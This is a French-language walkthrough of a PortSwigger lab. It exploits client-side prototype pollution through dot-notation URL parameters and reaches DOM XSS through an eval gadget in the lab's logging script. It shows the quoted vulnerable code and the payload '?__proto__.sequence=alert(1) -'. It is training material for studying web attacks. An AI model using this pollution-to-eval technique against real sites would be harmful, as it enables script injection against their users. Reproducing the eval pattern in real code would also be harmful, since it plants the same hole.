---
icon: code-branch
---

# DOM XSS via un vecteur alternatif de prototype pollution

### DOM XSS via an alternative prototype pollution vector

{% embed url="https://portswigger.net/web-security/prototype-pollution/client-side/lab-prototype-pollution-dom-xss-via-an-alternative-prototype-pollution-vector" %}

#### Contexte du lab

L’application exécute du JavaScript côté navigateur et construit certains objets à partir des paramètres d’URL. Le but est de **polluer `Object.prototype`** (donc d’injecter une propriété qui sera héritée par d’autres objets), puis de trouver un **“gadget”** dans le code qui réutilise cette propriété d’une façon dangereuse (ici via `eval`), afin d’exécuter `alert()`.

#### Analyse de la source de pollution

**Test initial (non fonctionnel)**

Le premier test consiste à injecter une propriété via l’URL :

<pre class="language-javascript"><code class="lang-javascript"><strong>/?__proto__[foo]=bar
</strong></code></pre>

Après vérification dans la console :

```javascript
console.log({}.foo) 
```

Le résultat est `undefined`, et aucune propriété n’apparaît dans `Object.prototype`.

<figure><img src="../../.gitbook/assets/image (116).png" alt="" width="563"><figcaption></figcaption></figure>

Conclusion : le parseur de paramètres utilisé par l’application **ne traite pas la notation avec crochets** pour `__proto__`.

```javascript
Object.prototype 
```

<figure><img src="../../.gitbook/assets/image (117).png" alt=""><figcaption></figcaption></figure>

**Vecteur alternatif fonctionnel**

En utilisant une notation avec un point :

```javascript
?__proto__.foo=bar
```

Cette fois-ci :

```javascript
console.log({}.foo)
```

Retourne bien `bar`.

<figure><img src="../../.gitbook/assets/image (118).png" alt="" width="563"><figcaption></figcaption></figure>

La pollution de `Object.prototype` fonctionne avec ce format, ce qui indique que le parseur accepte la notation `__proto__.clé`.

#### Identification du gadget

Le fichier `searchLoggerAlternative.js` contient le code suivant :

```javascript
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    window.macros = {};
    window.manager = {params: $.parseParams(new URL(location)), macro(property) {
            if (window.macros.hasOwnProperty(property))
                return macros[property]
        }};
    let a = manager.sequence || 1;
    manager.sequence = a + 1;

    eval('if(manager && manager.sequence){ manager.macro('+manager.sequence+') }');

    if(manager.params && manager.params.search) {
        await logQuery('/logger', manager.params);
    }
}

window.addEventListener("load", searchLogger);
```

Points clés :

* `manager.sequence` peut être hérité depuis `Object.prototype`.
* Sa valeur est intégrée **directement dans une chaîne passée à `eval()`**.
* Aucune validation n’est effectuée sur le type ou le contenu.

`eval()` constitue donc un **gadget exploitable**.

#### Exploitation

On pollue la propriété `sequence` sur le prototype global :

```javascript
?__proto__.sequence=alert(1) -
```

Déroulement :

* `manager.sequence` récupère la valeur polluée depuis `Object.prototype`.
* L’opération `a + 1` transforme la chaîne en `alert(1) -1`.
* Cette valeur est injectée dans la chaîne exécutée par `eval()`.

Résultat :

* `alert(1)` est exécuté au chargement de la page.
* Le **DOM XSS est déclenché avec succès**.

<figure><img src="../../.gitbook/assets/image (119).png" alt=""><figcaption></figcaption></figure>
